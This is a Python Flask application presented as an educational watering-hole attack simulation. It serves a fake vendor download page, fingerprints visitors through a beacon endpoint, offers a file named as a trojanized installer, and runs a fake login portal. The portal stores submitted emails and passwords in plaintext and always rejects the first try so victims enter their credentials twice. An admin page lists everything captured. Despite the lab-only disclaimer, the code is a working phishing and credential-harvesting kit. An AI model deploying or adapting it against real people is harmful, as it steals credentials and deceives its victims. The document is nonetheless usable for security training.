"""
Watering Hole Attack Simulation - Educational InfoSec Demo
Flask backend: serves fake vendor page, logs visitor fingerprints, serves payload.
FOR EDUCATIONAL USE ONLY - controlled lab environment
"""

import sqlite3
import os
import json
from datetime import datetime, timezone
from flask import Flask, render_template, request, jsonify, send_from_directory, redirect

app = Flask(__name__)

DB_PATH = os.path.join(os.path.dirname(__file__), "data", "visitors.db")
DOWNLOAD_DIR = os.path.join(os.path.dirname(__file__), "downloads")


def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    os.makedirs(DOWNLOAD_DIR, exist_ok=True)
    conn = get_db()
    conn.execute("""
        CREATE TABLE IF NOT EXISTS visits (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp   TEXT NOT NULL,
            ip          TEXT,
            user_agent  TEXT,
            referrer    TEXT,
            fingerprint TEXT,
            event_type  TEXT DEFAULT 'page_load'
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS credentials (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp   TEXT NOT NULL,
            ip          TEXT,
            user_agent  TEXT,
            email       TEXT,
            password    TEXT,
            attempt     INTEGER DEFAULT 1
        )
    """)
    conn.commit()
    conn.close()


def log_event(ip, user_agent, referrer, fingerprint, event_type="page_load"):
    conn = get_db()
    conn.execute(
        "INSERT INTO visits (timestamp, ip, user_agent, referrer, fingerprint, event_type) VALUES (?,?,?,?,?,?)",
        (datetime.now(timezone.utc).isoformat(), ip, user_agent, referrer, json.dumps(fingerprint), event_type)
    )
    conn.commit()
    conn.close()


# ── Routes ──────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    """Serve the fake vendor landing/download page."""
    return render_template("index.html")


@app.route("/api/beacon", methods=["POST"])
def beacon():
    """
    Receives visitor fingerprint data from beacon.js.
    Logs: IP, UA, screen size, timezone, language, referrer, cookies enabled.
    """
    data = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    referrer = request.headers.get("Referer", data.get("referrer", "direct"))

    fingerprint = {
        "screen":       data.get("screen"),
        "timezone":     data.get("timezone"),
        "language":     data.get("language"),
        "platform":     data.get("platform"),
        "cookies":      data.get("cookies"),
        "do_not_track": data.get("doNotTrack"),
        "color_depth":  data.get("colorDepth"),
        "plugins":      data.get("plugins"),
    }

    log_event(ip, ua, referrer, fingerprint, event_type="page_load")
    return jsonify({"status": "ok"})


@app.route("/download")
def download():
    """
    Simulates serving a trojanized installer.
    Logs the download event, then serves the harmless payload.
    """
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    referrer = request.headers.get("Referer", "direct")

    log_event(ip, ua, referrer, {}, event_type="download")
    return send_from_directory(DOWNLOAD_DIR, "NetScanPro_Setup.exe", as_attachment=True)


@app.route("/login", methods=["GET"])
def login():
    """Fake account portal login page."""
    error = request.args.get("error")
    return render_template("login.html", error=error)


@app.route("/login", methods=["POST"])
def login_post():
    """
    Captures submitted credentials.
    Classic double-entry trick: always return 'invalid password'
    so the victim re-enters, confirming the capture.
    """
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    email = request.form.get("email", "").strip()
    password = request.form.get("password", "")

    # Count prior attempts from this IP to track the double-entry
    conn = get_db()
    prior = conn.execute(
        "SELECT COUNT(*) FROM credentials WHERE ip=?", (ip,)
    ).fetchone()[0]
    attempt = prior + 1

    conn.execute(
        "INSERT INTO credentials (timestamp, ip, user_agent, email, password, attempt) VALUES (?,?,?,?,?,?)",
        (datetime.now(timezone.utc).isoformat(), ip, ua, email, password, attempt)
    )
    conn.commit()
    conn.close()

    # Also log a credential event in visits for the timeline
    log_event(ip, ua, request.headers.get("Referer", "direct"), {"email": email}, event_type="credential")

    # Always reject — victim re-enters, giving a second capture
    return redirect("/login?error=1")


@app.route("/admin")
def admin():
    """Admin dashboard — shows visit records and captured credentials."""
    conn = get_db()
    visit_rows = conn.execute(
        "SELECT * FROM visits ORDER BY id DESC LIMIT 500"
    ).fetchall()
    cred_rows = conn.execute(
        "SELECT * FROM credentials ORDER BY id DESC LIMIT 500"
    ).fetchall()
    conn.close()

    visits = []
    for row in visit_rows:
        v = dict(row)
        try:
            v["fingerprint"] = json.loads(v["fingerprint"] or "{}")
        except Exception:
            v["fingerprint"] = {}
        visits.append(v)

    credentials = [dict(r) for r in cred_rows]

    stats = {
        "total_visits":      len([v for v in visits if v["event_type"] == "page_load"]),
        "total_downloads":   len([v for v in visits if v["event_type"] == "download"]),
        "total_credentials": len(credentials),
        "unique_ips":        len(set(v["ip"] for v in visits)),
    }

    return render_template("admin.html", visits=visits, credentials=credentials, stats=stats)


@app.route("/admin/clear", methods=["POST"])
def clear_logs():
    conn = get_db()
    conn.execute("DELETE FROM visits")
    conn.execute("DELETE FROM credentials")
    conn.commit()
    conn.close()
    return redirect("/admin")


if __name__ == "__main__":
    init_db()
    print("[*] Watering Hole Simulation running at http://127.0.0.1:5000")
    print("[*] Admin dashboard: http://127.0.0.1:5000/admin")
    print("[!] FOR EDUCATIONAL USE IN CONTROLLED LAB ONLY")
    app.run(debug=True, host="0.0.0.0", port=5000)
